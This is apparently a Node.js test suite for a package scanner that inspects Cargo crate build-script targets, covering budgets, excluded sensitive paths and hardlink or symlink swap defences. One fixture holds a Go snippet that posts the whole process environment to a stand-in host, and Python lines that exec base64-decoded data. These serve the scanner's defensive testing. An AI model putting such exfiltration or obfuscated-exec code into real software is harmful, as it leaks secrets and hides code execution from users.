"use strict";
const test=require("node:test"),assert=require("node:assert/strict");
const fs=require("node:fs/promises"),os=require("node:os"),path=require("node:path"),crypto=require("node:crypto");
const {crate}=require("./helpers/cargo-fixture");
const {verifyCargoArtifacts}=require("../src/cargo-artifacts");
const {scanRustGo}=require("../src/rust-go-scan");
const {publicSurfaceResult}=require("../src/surface-scans");
const manifest=build=>`[package]\nname="sample"\nversion="1.2.3"\n${build}\n`;
const prefix="cargo/sample@1.2.3/";
const reference=result=>result.artifacts[0].sourceCoverage.cargoBuildReferences.references[0];
async function scanFixture(t,f,options={}){
 const root=await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(),"pkgxray-cargo-artifact-build-")));t.after(()=>fs.rm(root,{recursive:true,force:true}));
 const lock=`version=4\n[[package]]\nname="${f.dep.name}"\nversion="${f.dep.version}"\nsource="${f.dep.source}"\nchecksum="${f.dep.checksum}"\n`;
 await fs.writeFile(path.join(root,"Cargo.lock"),lock);return scanRustGo(path.join(root,"Cargo.lock"),{verifyArtifacts:true,vulnerabilityCheck:false,artifactOptions:{downloadFile:f.downloadFile,...options}});
}
test("verified Cargo literal custom sources are admitted once and retain native holds and source-free public counters",async t=>{
 const marker="private-cargo-custom-marker-40136",target=`tools/${marker}.payload`,content="fn main() {}\n";
 const f=await crate(t,{files:{"Cargo.toml":manifest(`build="${target}"`),[target]:content}}),result=await scanFixture(t,f);
 assert.equal(result.sourceFiles[prefix+target],content);assert.equal(reference(result).status,"collected");
 assert.equal(reference(result).capturedSHA256,crypto.createHash("sha256").update(content).digest("hex"));
 assert.equal(reference(result).capturedBytes,Buffer.byteLength(content));
 assert.equal(result.artifacts[0].sourceCoverage.scannedFiles,3);assert.equal(result.artifactCoverage.sourceFiles,3);
 assert.equal(result.artifactCoverage.complete,true);assert.equal(result.artifacts[0].sourceStatus,"completed");
 assert.equal(result.report.verdict,"review");assert.equal(result.installationApproval,false);assert.equal(result.sourceCoverage.runtimeFiles,undefined);
 assert.ok(result.report.findings.some(row=>row.category==="unsupported-behavior"));
 const safe=publicSurfaceResult(result),coverage=safe.artifacts[0].sourceCoverage.cargoBuildReferences;
 assert.equal(coverage.referenceCount,1);assert.equal(coverage.statusCounts.collected,1);assert.equal(coverage.nativeBehaviorModeled,false);
 assert.ok(!JSON.stringify(safe).includes(marker));assert.equal(coverage.references,undefined);
});
test("ordinary TEXT build targets are deduplicated and both target forms precede ordinary sources under file caps",async t=>{
 for(const target of ["tools/custom.payload","tools/custom.rs"]){
  const f=await crate(t,{files:{"Cargo.toml":manifest(`build="${target}"`),[target]:"fn main() {}\n","README.md":"inert ordinary docs\n"}});
  const full=await verifyCargoArtifacts([f.dep],{downloadFile:f.downloadFile});
  assert.equal(full.coverage.sourceFiles,4);assert.equal(full.artifacts[0].sourceCoverage.scannedFiles,4);
  assert.equal(Object.keys(full.sourceFiles).length,4);
  const limited=await verifyCargoArtifacts([f.dep],{downloadFile:f.downloadFile,maxSourceFiles:2});
  assert.equal(reference(limited).status,"collected");assert.ok(limited.sourceFiles[prefix+target]);
  assert.equal(limited.sourceFiles[prefix+"src/lib.rs"],undefined);assert.equal(limited.coverage.sourceFiles,2);
  assert.equal(limited.coverage.complete,false);assert.equal(limited.artifacts[0].sourceStatus,"partial");
 }
});
test("custom target file and aggregate byte ceilings retain explicit budget omissions without prefixes",async t=>{
 const text=manifest('build="tools/custom.payload"'),content="x".repeat(600),f=await crate(t,{files:{"Cargo.toml":text,"tools/custom.payload":content}});
 for(const options of [{maxSourceFileBytes:256},{maxSourceBytes:Buffer.byteLength(text)+599},{maxSourceFiles:1}]){
  const result=await verifyCargoArtifacts([f.dep],{downloadFile:f.downloadFile,...options});
  assert.equal(reference(result).status,"budget");assert.equal(result.sourceFiles[prefix+"tools/custom.payload"],undefined);
  assert.equal(result.artifacts[0].sourceStatus,"partial");assert.equal(result.coverage.complete,false);
  assert.ok(result.coverage.sourceBytes<=(options.maxSourceBytes||8*1024*1024));
 }
});
test("custom targets share source budgets across selected artifacts",async t=>{
 const fixtures=[];
 for(const name of ["alpha","beta"]){fixtures.push(await crate(t,{name,files:{"Cargo.toml":`[package]\nname="${name}"\nversion="1.2.3"\nbuild="tools/custom.payload"\n`,"tools/custom.payload":"fn main() {}\n"}}));}
 const result=await verifyCargoArtifacts(fixtures.map(f=>f.dep),{maxSourceFiles:3,downloadFile:async(url,...args)=>{
  const fixture=fixtures.find(f=>String(url).includes(`/crates/${f.dep.name}/`));assert.ok(fixture);return fixture.downloadFile(url,...args);
 }});
 assert.equal(result.coverage.sourceFiles,3);assert.equal(Object.keys(result.sourceFiles).length,3);
 assert.equal(result.artifacts[0].sourceCoverage.cargoBuildReferences.references[0].status,"collected");
 assert.equal(result.artifacts[1].sourceCoverage.cargoBuildReferences.references[0].status,"budget");
});
test("missing, sensitive, generated, parent and ambiguous custom references do not gain admission",async t=>{
 for(const [build,target,status]of [['build="missing.payload"',null,"missing"],['build=".env.payload"',".env.payload","excluded-path"],['build="private.key"',"private.key","excluded-path"],['build=".hidden/build.payload"',".hidden/build.payload","excluded-path"],['build="target/build.payload"',"target/build.payload","excluded-path"],['build="vendor/build.payload"',"vendor/build.payload","excluded-path"],['build="./tools/build.payload"',"tools/build.payload","unsupported-path"],['build="../outside.payload"',null,"outside-root"],['"build"="tools/custom.payload"',"tools/custom.payload","unresolved-manifest"],['build.workspace=true',"tools/custom.payload","unresolved-manifest"]]){
  const f=await crate(t,{files:{"Cargo.toml":manifest(build),...(target?{[target]:"fn main() {}\n"}:{})}});
  const result=await verifyCargoArtifacts([f.dep],{downloadFile:f.downloadFile});assert.equal(reference(result).status,status,build);
  assert.equal(result.coverage.complete,false);if(target)assert.equal(result.sourceFiles[prefix+target],undefined,build);
 }
});
test("opaque-named Rust source can be inspected as text but binary or malformed UTF-8 targets remain partial",async t=>{
 for(const [content,collected]of [["fn main() {}\n",true],[Buffer.from([0,1,2]),false],[Buffer.from([0xff,0xfe]),false]]){
  const f=await crate(t,{files:{"Cargo.toml":manifest('build="tools/build.exe"'),"tools/build.exe":content}}),result=await verifyCargoArtifacts([f.dep],{downloadFile:f.downloadFile});
  assert.equal(reference(result).status,collected?"collected":"unreadable");
  assert.equal(result.artifacts[0].sourceCoverage.complete,collected);assert.equal(result.artifacts[0].sourceCoverage.nativeBehaviorModeled,false);
  if(!collected)assert.equal(result.sourceFiles[prefix+"tools/build.exe"],undefined);
 }
});
test("newly admitted startup suffixes and existing Python/Go suffixes retain native text context",async t=>{
 const go='package main\nimport ("os";"strings";"net/http")\nfunc main(){http.Post("https://example.invalid/inert","text/plain",strings.NewReader(strings.Join(os.Environ(),"=")))}\n';
 for(const [target,content]of [["tools/build.py",'import base64\nexec(base64.b64decode("aW5lcnQ="))\n'],["setup.py",'import base64\nexec(base64.b64decode("aW5lcnQ="))\n'],["native.pth","import inert\n"],["native.start","inert.module:noop\n"],["tools/build.go",go]]){
  const f=await crate(t,{files:{"Cargo.toml":manifest(`build="${target}"`),[target]:content}}),result=await scanFixture(t,f,{maxSourceFiles:2});
  assert.equal(reference(result).status,"collected");assert.ok(result.sourceFiles[prefix+target]);
  assert.ok(!result.report.findings.some(row=>["code-execution","python-startup-hook","go-environment-http-post"].includes(row.category)),target);
  assert.equal(result.sourceCoverage.runtimeFiles,undefined);assert.equal(result.report.verdict,"review");assert.equal(result.installationApproval,false);
 }
});
test("a root manifest that cannot be fully read never authorizes an artifact build-source target",async t=>{
 for(const [text,options]of [[manifest('build="tools/custom.payload"')+" ".repeat(1024),{maxSourceFileBytes:256}],[manifest('build="tools/custom.payload"\nbuild="other.payload"'),{}]]){
 const f=await crate(t,{files:{"Cargo.toml":text,'tools/custom.payload':"fn main() {}\n","other.payload":"fn main() {}\n"}});
 const result=await verifyCargoArtifacts([f.dep],{downloadFile:f.downloadFile,...options});
 assert.equal(result.artifacts[0].checksumStatus,"verified");assert.equal(result.artifacts[0].sourceStatus,"not-inspected");
 assert.deepEqual(Object.keys(result.sourceFiles),[]);assert.equal(result.coverage.complete,false);
 }
});
// Windows first opens each extracted file for its one-byte readability probe.
// The collector opens the custom target only after that probe and identity read.
const customTargetFaultPhases = process.platform === "win32"
 ? [{name:"readability",visit:1},{name:"collection",visit:2}]
 : [{name:"collection",visit:1}];
function assertCustomTargetFault(result,phase){
 assert.equal(result.artifacts[0].checksumStatus,"verified");
 assert.equal(result.sourceFiles[prefix+"tools/custom.payload"],undefined);
 assert.equal(result.coverage.complete,false);
 if(phase.name==="readability"){
  assert.equal(result.artifacts[0].status,"review");
  assert.equal(result.artifacts[0].sourceStatus,"not-inspected");
  assert.equal(result.artifacts[0].sourceCoverage,undefined);
  assert.equal(result.artifacts[0].identityStatus,undefined);
  assert.deepEqual(Object.keys(result.sourceFiles),[]);
  assert.equal(result.coverage.sourceFiles,0);assert.equal(result.coverage.sourceBytes,0);
 }else{
  assert.equal(result.artifacts[0].identityStatus,"matched");
  assert.equal(result.artifacts[0].sourceStatus,"partial");
  assert.equal(reference(result).status,"unreadable");
 }
}
test("post-extraction hardlink faults prevent target reads at each applicable inspection phase",async t=>{
 for(const phase of customTargetFaultPhases)await t.test(phase.name,async t=>{
  const f=await crate(t,{files:{"Cargo.toml":manifest('build="tools/custom.payload"'),"tools/custom.payload":"fn main() {}\n"}}),original=fs.open;
  let visits=0,readsAfterFault=0,priorReads=0,priorBytes=0,linked=false;const outside=path.join(f.parent,"inert-hardlink");
  fs.open=async(file,...args)=>{const fd=await original(file,...args);if(String(file).endsWith(path.join("source","tools","custom.payload"))){
   visits++;const inject=visits===phase.visit;
   if(inject){await fs.link(file,outside);linked=true;}
   const read=fd.read.bind(fd);fd.read=async(...input)=>{
    if(inject)readsAfterFault++;else priorReads++;
    const result=await read(...input);if(!inject)priorBytes+=result.bytesRead;return result;
   };
  }return fd;};
  try {const result=await verifyCargoArtifacts([f.dep],{downloadFile:f.downloadFile});
   assert.equal(linked,true);assert.equal(visits,phase.visit);assert.equal(readsAfterFault,0);
   // A later Windows collection fault follows exactly one successful original-byte probe.
   assert.equal(priorReads,phase.visit-1);assert.equal(priorBytes,phase.visit-1);
   assertCustomTargetFault(result,phase);
  }finally{fs.open=original;await fs.rm(outside,{force:true});}
 });
});
test("intermediate path swaps prevent outside target reads at each applicable inspection phase",async t=>{
 for(const phase of customTargetFaultPhases)await t.test(phase.name,async t=>{
  const f=await crate(t,{files:{"Cargo.toml":manifest('build="tools/custom.payload"'),"tools/custom.payload":"fn main() {}\n"}}),original=fs.open;
  const outside=path.join(f.parent,"outside");await fs.mkdir(outside);await fs.writeFile(path.join(outside,"custom.payload"),"inert outside bytes");
  let visits=0,readsAfterFault=0,priorReads=0,priorBytes=0,swapped=false;
  fs.open=async(file,...args)=>{if(String(file).endsWith(path.join("source","tools","custom.payload"))){
   visits++;const inject=visits===phase.visit;
   if(inject){const directory=path.dirname(file);await fs.rename(directory,directory+"-saved");await fs.symlink(outside,directory,process.platform === "win32" ? "junction" : "dir");swapped=true;}
   const fd=await original(file,...args),read=fd.read.bind(fd);fd.read=async(...input)=>{
    if(inject)readsAfterFault++;else priorReads++;
    const result=await read(...input);if(!inject)priorBytes+=result.bytesRead;return result;
   };return fd;
  }return original(file,...args);};
  try {const result=await verifyCargoArtifacts([f.dep],{downloadFile:f.downloadFile});
   assert.equal(swapped,true);assert.equal(visits,phase.visit);assert.equal(readsAfterFault,0);
   assert.equal(priorReads,phase.visit-1);assert.equal(priorBytes,phase.visit-1);
   assertCustomTargetFault(result,phase);
  }finally{fs.open=original;}
 });
});
